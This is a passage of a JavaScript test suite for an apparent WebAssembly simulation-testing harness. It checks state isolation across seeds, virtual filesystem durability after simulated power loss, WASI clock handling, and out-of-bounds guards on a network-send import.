    // Section 6 exported mutable v128 global (valtype=0x7b, mut=0x01, init=v128.const 0)
    const mutV128DefWasm = buildMinimalWasm([
      wasmSection(5, [0x01, 0x00, 0x01]),
      wasmSection(6, [
        0x01,
        0x7b, 0x01,
        0xfd, 0x0c, ...new Array(16).fill(0),
        0x0b,
      ]),
      wasmSection(7, [
        0x02,
        ...wasmStr("memory"), 0x02, 0x00,
        ...wasmStr("v"), 0x03, 0x00,
      ]),
    ]);
    assert.equal(wasmCanReuseInPlace(mutV128DefWasm), false, "host wasmCanReuseInPlace must reject Sec 6 mutable v128");
    assert.equal(harnessCanReuse(mutV128DefWasm), false, "harness wasmCanReuseInPlace must reject Sec 6 mutable v128");

    // Section 2 imported mutable v128 global (kind=0x03, valtype=0x7b, mut=0x01)
    const mutV128ImpWasm = buildMinimalWasm([
      wasmSection(2, [
        0x01,
        ...wasmStr("env"), ...wasmStr("vg"), 0x03, 0x7b, 0x01,
      ]),
      wasmSection(5, [0x01, 0x00, 0x01]),
      wasmSection(7, [
        0x02,
        ...wasmStr("memory"), 0x02, 0x00,
        ...wasmStr("vg"), 0x03, 0x00,
      ]),
    ]);
    assert.equal(wasmCanReuseInPlace(mutV128ImpWasm), false, "host wasmCanReuseInPlace must reject Sec 2 mutable v128");
    assert.equal(harnessCanReuse(mutV128ImpWasm), false, "harness wasmCanReuseInPlace must reject Sec 2 mutable v128");

    // Section 6 immutable v128 global (valtype=0x7b, mut=0x00) -> wasmCanReuseInPlace allows (not mutable)
    const constV128DefWasm = buildMinimalWasm([
      wasmSection(5, [0x01, 0x00, 0x01]),
      wasmSection(6, [
        0x01,
        0x7b, 0x00,
        0xfd, 0x0c, ...new Array(16).fill(0),
        0x0b,
      ]),
      wasmSection(7, [0x01, ...wasmStr("memory"), 0x02, 0x00]),
    ]);
    assert.equal(wasmCanReuseInPlace(constV128DefWasm), true);
    assert.equal(harnessCanReuse(constV128DefWasm), true);

    // Runtime test: real WASM module with an exported mutable v128 global that increments lane 0 on each spock_run
    // and prints ('0' + lane0). Even if caller forces `can_reuse_in_place: true`, createWarmSnapshot catches
    // `v.value` throwing on v128 and disables in-place reuse so EVERY seed prints "0" with zero leak!
    const v128LeakWasm = buildMinimalWasm([
      wasmSection(1, [
        0x02,
        0x60, 0x04, 0x7f, 0x7f, 0x7f, 0x7f, 0x01, 0x7f, // type 0: fd_write
        0x60, 0x02, 0x7e, 0x7e, 0x00,                   // type 1: spock_run
      ]),
      wasmSection(2, [
        0x01,
        ...wasmStr("wasi_snapshot_preview1"), ...wasmStr("fd_write"), 0x00, 0x00,
      ]),
      wasmSection(3, [0x01, 0x01]),
      wasmSection(5, [0x01, 0x00, 0x01]),
      // Global 0: exported mutable v128 = zero
      wasmSection(6, [
        0x01,
        0x7b, 0x01,
        0xfd, 0x0c, ...new Array(16).fill(0),
        0x0b,
      ]),
      wasmSection(7, [
        0x03,
        ...wasmStr("memory"), 0x02, 0x00,
        ...wasmStr("spock_run"), 0x00, 0x01,
        ...wasmStr("g_v128"), 0x03, 0x00,
      ]),
      // spock_run:
      //   lane0 = i32x4.extract_lane 0 (global.get 0)  [0xfd, 0x1b, 0x00]
      //   mem[0] = 48 + lane0
      //   fd_write(1, iov(0, 1), 1, 32)
      //   global.set 0 (i32x4.replace_lane 0 (global.get 0) (lane0 + 1)) [0xfd, 0x1c, 0x00]
      wasmSection(10, [
        0x01,
        ...(() => {
          const body = [
            0x01, 0x01, 0x7f, // 1 local i32 (idx 2)
            0x23, 0x00, 0xfd, 0x1b, 0x00, 0x21, 0x02, // local.set 2 = extract_lane 0 (g0)
            0x41, 0x00, 0x41, 48, 0x20, 0x02, 0x6a, 0x3a, 0x00, 0x00, // mem[0] = 48 + local2
            0x41, 16, 0x41, 0x00, 0x36, 0x02, 0x00,
            0x41, 20, 0x41, 0x01, 0x36, 0x02, 0x00,
            0x41, 0x01, 0x41, 16, 0x41, 0x01, 0x41, 32, 0x10, 0x00, 0x1a,
            0x23, 0x00, 0x20, 0x02, 0x41, 0x01, 0x6a, 0xfd, 0x1c, 0x00, 0x24, 0x00, // g0 = replace_lane 0 (g0, local2+1)
            0x0b,
          ];
          return [...lebU32(body.length), ...body];
        })(),
      ]),
    ]);

    const seen = [];
    const harness = await loadDstHarnessInstance(v128LeakWasm, (_src, traceText) => {
      seen.push(traceText);
      return { outcome: { kind: "matches" } };
    });
    const res = await harness.fetch(
      new Request("https://tier1-dst.internal/run", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          seed_start: 0,
          seed_end: 3,
          steps: 5,
          wasm_hash: "d".repeat(64),
          can_reuse_in_place: true, // force warmSnap path to exercise createWarmSnapshot fallback!
          spec_source: "model M { init = S::init; next = S::next; }",
        }),
      }),
    );
    assert.equal(res.status, 200);
    assert.deepEqual(seen, ["0", "0", "0"], "unreadable v128 global must disable in-place reuse and never leak");

    // Verify exported immutable i32 global still permits in-place reuse while mutable i32 global is restored
    const mixedI32Wasm = buildMinimalWasm([
      wasmSection(1, [
        0x02,
        0x60, 0x04, 0x7f, 0x7f, 0x7f, 0x7f, 0x01, 0x7f,
        0x60, 0x02, 0x7e, 0x7e, 0x00,
      ]),
      wasmSection(2, [
        0x01,
        ...wasmStr("wasi_snapshot_preview1"), ...wasmStr("fd_write"), 0x00, 0x00,
      ]),
      wasmSection(3, [0x01, 0x01]),
      wasmSection(5, [0x01, 0x00, 0x01]),
      wasmSection(6, [
        0x02,
        0x7f, 0x00, 0x41, 0x05, 0x0b, // global 0: const i32 = 5 (exported)
        0x7f, 0x01, 0x41, 0x00, 0x0b, // global 1: mut i32 = 0 (exported)
      ]),
      wasmSection(7, [
        0x04,
        ...wasmStr("memory"), 0x02, 0x00,
        ...wasmStr("spock_run"), 0x00, 0x01,
        ...wasmStr("g_const"), 0x03, 0x00,
        ...wasmStr("g_mut"), 0x03, 0x01,
      ]),
      wasmSection(10, [
        0x01,
        ...(() => {
          const body = [
            0x00,
            0x41, 0x00, 0x41, 48, 0x23, 0x01, 0x6a, 0x3a, 0x00, 0x00,
            0x41, 16, 0x41, 0x00, 0x36, 0x02, 0x00,
            0x41, 20, 0x41, 0x01, 0x36, 0x02, 0x00,
            0x41, 0x01, 0x41, 16, 0x41, 0x01, 0x41, 32, 0x10, 0x00, 0x1a,
            0x23, 0x01, 0x41, 0x01, 0x6a, 0x24, 0x01,
            0x0b,
          ];
          return [...lebU32(body.length), ...body];
        })(),
      ]),
    ]);
    const origWasmInstance = WebAssembly.Instance;
    let mixedInstances = 0;
    const mixedSeen = [];
    const harnessMixed = await loadDstHarnessInstance(mixedI32Wasm, (_src, traceText) => {
      mixedSeen.push(traceText);
      return { outcome: { kind: "matches" } };
    });
    globalThis.WebAssembly.Instance = new Proxy(origWasmInstance, {
      construct(target, args) {
        mixedInstances += 1;
        return new target(...args);
      },
    });
    try {
      const r = await harnessMixed.fetch(
        new Request("https://tier1-dst.internal/run", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            seed_start: 0,
            seed_end: 3,
            steps: 5,
            wasm_hash: "e".repeat(64),
            can_reuse_in_place: wasmCanReuseInPlace(mixedI32Wasm),
            spec_source: "model M { init = S::init; next = S::next; }",
          }),
        }),
      );
      assert.equal(r.status, 200);
      assert.equal(mixedInstances, 1, "exported immutable i32 global must still permit in-place reuse");
      assert.deepEqual(mixedSeen, ["0", "0", "0"], "exported mutable i32 global must be restored across seeds");
    } finally {
      globalThis.WebAssembly.Instance = origWasmInstance;
    }
  });

  it("R5-B-05: calls VirtualFs.syncAll() before clone() so boot-written files survive vfs_power_loss() in both reusable and non-reusable hasSpockRun branches", async () => {
    // 1. Unit test VirtualFs.syncAll() directly
    const { VirtualFs } = await extractHarnessHelpers();
    const vfs = new VirtualFs();
    vfs.files.set("/boot.cfg", { dirty: new Uint8Array([65, 66]), durable: null });
    vfs.syncAll();
    vfs.files.set("/ephemeral.tmp", { dirty: new Uint8Array([99]), durable: null });
    vfs.powerLoss();
    assert.deepEqual(Array.from(vfs.files.get("/boot.cfg")?.dirty ?? []), [65, 66]);
    assert.equal(vfs.files.has("/ephemeral.tmp"), false);

    // 2. End-to-end WASM test for BOTH reusable (no hidden mutable globals) and non-reusable (hidden mutable global)
    //    _start writes "OK" to "boot.dat" without fd_sync; spock_run calls vfs_power_loss(),
    //    then opens & reads "boot.dat" and writes it to stdout!
    const buildPowerLossBootWasm = (includeHiddenMutGlobal) => {
      const sections = [
        wasmSection(1, [
          0x06,
          // type 0: path_open(i32,i32,i32,i32,i32,i64,i64,i32,i32)->i32
          0x60, 0x09, 0x7f, 0x7f, 0x7f, 0x7f, 0x7f, 0x7e, 0x7e, 0x7f, 0x7f, 0x01, 0x7f,
          // type 1: fd_write / fd_read (i32,i32,i32,i32)->i32
          0x60, 0x04, 0x7f, 0x7f, 0x7f, 0x7f, 0x01, 0x7f,
          // type 2: fd_close (i32)->i32
          0x60, 0x01, 0x7f, 0x01, 0x7f,
          // type 3: vfs_power_loss ()->i32
          0x60, 0x00, 0x01, 0x7f,
          // type 4: _start ()->()
          0x60, 0x00, 0x00,
          // type 5: spock_run (i64,i64)->()
          0x60, 0x02, 0x7e, 0x7e, 0x00,
        ]),
        wasmSection(2, [
          0x05,
          ...wasmStr("wasi_snapshot_preview1"), ...wasmStr("path_open"), 0x00, 0x00, // func 0
          ...wasmStr("wasi_snapshot_preview1"), ...wasmStr("fd_write"), 0x00, 0x01,  // func 1
          ...wasmStr("wasi_snapshot_preview1"), ...wasmStr("fd_read"), 0x00, 0x01,   // func 2
          ...wasmStr("wasi_snapshot_preview1"), ...wasmStr("fd_close"), 0x00, 0x02,  // func 3
          ...wasmStr("spock_dst"), ...wasmStr("vfs_power_loss"), 0x00, 0x03,         // func 4
        ]),
        wasmSection(3, [0x02, 0x04, 0x05]), // func 5=_start, func 6=spock_run
        wasmSection(5, [0x01, 0x00, 0x01]),
      ];
      if (includeHiddenMutGlobal) {
        sections.push(wasmSection(6, [0x01, 0x7f, 0x01, 0x41, 0x00, 0x0b]));
      }
      sections.push(
        wasmSection(7, [
          0x03,
          ...wasmStr("memory"), 0x02, 0x00,
          ...wasmStr("_start"), 0x00, 0x05,
          ...wasmStr("spock_run"), 0x00, 0x06,
        ]),
        wasmSection(10, [
          0x02,
          // _start:
          //   mem[0..8] = "boot.dat", mem[8..10] = "OK"
          //   path_open(3, 0, 0, 8, 1(CREAT), 0n, 0n, 0, 32) -> fd at mem[32]
          //   iov at mem[16] = (8, 2)
          //   fd_write(mem[32], 16, 1, 36)
          //   fd_close(mem[32])  (NO fd_sync!)
          ...(() => {
            const body = [
              0x00,
              0x41, 0x03, 0x41, 0x00, 0x41, 0x00, 0x41, 0x08, 0x41, 0x01,
              0x42, 0x00, 0x42, 0x00, 0x41, 0x00, 0x41, 32, 0x10, 0x00, 0x1a,
              0x41, 16, 0x41, 8, 0x36, 0x02, 0x00,
              0x41, 20, 0x41, 2, 0x36, 0x02, 0x00,
              0x41, 32, 0x28, 0x02, 0x00, 0x41, 16, 0x41, 1, 0x41, 36, 0x10, 0x01, 0x1a,
              0x41, 32, 0x28, 0x02, 0x00, 0x10, 0x03, 0x1a,
              0x0b,
            ];
            return [...lebU32(body.length), ...body];
          })(),
          // spock_run:
          //   vfs_power_loss()
          //   path_open(3, 0, 0, 8, 0, 0n, 0n, 0, 32) -> fd at mem[32]
          //   iov at mem[16] = (48, 2)
          //   fd_read(mem[32], 16, 1, 36) -> bytes read at mem[36]
          //   iov at mem[24] = (48, mem[36])
          //   fd_write(1, 24, 1, 40)
          ...(() => {
            const body = [
              0x00,
              0x10, 0x04, 0x1a, // vfs_power_loss()
              0x41, 0x03, 0x41, 0x00, 0x41, 0x00, 0x41, 0x08, 0x41, 0x00,
              0x42, 0x00, 0x42, 0x00, 0x41, 0x00, 0x41, 32, 0x10, 0x00, 0x1a,
              0x41, 16, 0x41, 48, 0x36, 0x02, 0x00,
              0x41, 20, 0x41, 2, 0x36, 0x02, 0x00,
              0x41, 32, 0x28, 0x02, 0x00, 0x41, 16, 0x41, 1, 0x41, 36, 0x10, 0x02, 0x1a,
              0x41, 24, 0x41, 48, 0x36, 0x02, 0x00,
              0x41, 28, 0x41, 36, 0x28, 0x02, 0x00, 0x36, 0x02, 0x00,
              0x41, 1, 0x41, 24, 0x41, 1, 0x41, 40, 0x10, 0x01, 0x1a,
              0x0b,
            ];
            return [...lebU32(body.length), ...body];
          })(),
        ]),
        // Data section: mem[0]="boot.dat", mem[8]="OK"
        wasmSection(11, [
          0x02,
          0x00, 0x41, 0x00, 0x0b, 0x08, ...Buffer.from("boot.dat"),
          0x00, 0x41, 8, 0x0b, 0x02, ...Buffer.from("OK"),
        ]),
      );
      return buildMinimalWasm(sections);
    };

    for (const [label, hiddenMut] of [["reusable", false], ["non-reusable", true]]) {
      const wasmBytes = buildPowerLossBootWasm(hiddenMut);
      assert.equal(wasmCanReuseInPlace(wasmBytes), !hiddenMut);
      const outputs = [];
      const h = await loadDstHarnessInstance(wasmBytes, (_src, traceText) => {
        outputs.push(traceText);
        return { outcome: { kind: "matches" } };
      });
      const r = await h.fetch(
        new Request("https://tier1-dst.internal/run", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            seed_start: 0,
            seed_end: 2,
            steps: 5,
            wasm_hash: hiddenMut ? "1".repeat(64) : "2".repeat(64),
            can_reuse_in_place: wasmCanReuseInPlace(wasmBytes),
            spec_source: "model M { init = S::init; next = S::next; }",
          }),
        }),
      );
      assert.equal(r.status, 200);
      assert.deepEqual(
        outputs,
        ["OK", "OK"],
        `R5-B-05 (${label}): boot-written file must survive vfs_power_loss() via syncAll()`,
      );
    }
  });

  it("R5-B-06: accepts WASI CPU clock IDs 2 and 3 mapped to virtualNs and traps with RangeError on net_send OOB before slicing/accounting", async () => {
    const { createWasiRuntime } = await extractHarnessHelpers();
    const rt = createWasiRuntime(7, 10, [], "{}", null);
    rt.state.memory = new WebAssembly.Memory({ initial: 1 }); // 65536 bytes
    const { wasi_snapshot_preview1: wasi, spock_dst: ext } = rt.imports;
    const dv = new DataView(rt.state.memory.buffer);

    // 1. CPU clock IDs 2 (process_cputime_id) & 3 (thread_cputime_id)
    ext.clock_skew_ns(999999n); // skew wall clock so clockId 0 != virtualNs
    wasi.sched_yield(); // virtualNs = 1000001000n
    for (const cid of [0, 1, 2, 3]) {
      assert.equal(wasi.clock_res_get(cid, 0), 0, `clock_res_get(${cid}) must succeed`);
      assert.equal(dv.getBigUint64(0, true), 1000n);
    }
    for (const badCid of [-1, 4, 99]) {
      assert.equal(wasi.clock_res_get(badCid, 0), 28, `clock_res_get(${badCid}) must return EINVAL`);
      assert.equal(wasi.clock_time_get(badCid, 0n, 8), 28, `clock_time_get(${badCid}) must return EINVAL`);
    }
    assert.equal(wasi.clock_time_get(1, 0n, 8), 0);
    assert.equal(wasi.clock_time_get(2, 0n, 16), 0);
    assert.equal(wasi.clock_time_get(3, 0n, 24), 0);
    const mono = dv.getBigUint64(8, true);
    const procCpu = dv.getBigUint64(16, true);
    const threadCpu = dv.getBigUint64(24, true);
    assert.equal(mono, 1000001000n);
    assert.equal(procCpu, mono, "clockId 2 must map to state.virtualNs");
    assert.equal(threadCpu, mono, "clockId 3 must map to state.virtualNs");

    // 2. spock_dst.net_send OOB trap BEFORE slicing/accounting
    const memLen = rt.state.memory.buffer.byteLength;
    assert.throws(
      () => ext.net_send(1, 2, memLen - 2, 8),
      (err) => err instanceof RangeError && /net_send oob/.test(err.message),
      "partial OOB net_send must throw RangeError('net_send oob')",
    );
    assert.throws(
      () => ext.net_send(1, 2, memLen + 16, 4),
      (err) => err instanceof RangeError && /net_send oob/.test(err.message),
      "fully OOB net_send must throw RangeError('net_send oob')",
    );
    assert.throws(
      () => ext.net_send(1, 2, 0xfffffff0, 32),
      (err) => err instanceof RangeError && /net_send oob/.test(err.message),
      "u32-wrapping OOB net_send must throw RangeError('net_send oob')",
    );
    assert.equal(ext.net_pending(2), 0, "OOB net_send must not enqueue any packet");
    assert.equal(rt.state.netQueuedBytes, 0, "OOB net_send must not increment netQueuedBytes");

    // In-bounds send right at the end of memory still succeeds
    assert.equal(ext.net_send(1, 2, memLen - 4, 4), 1);
    assert.equal(ext.net_pending(2), 1);
    assert.equal(rt.state.netQueuedBytes, 4);
  });
});


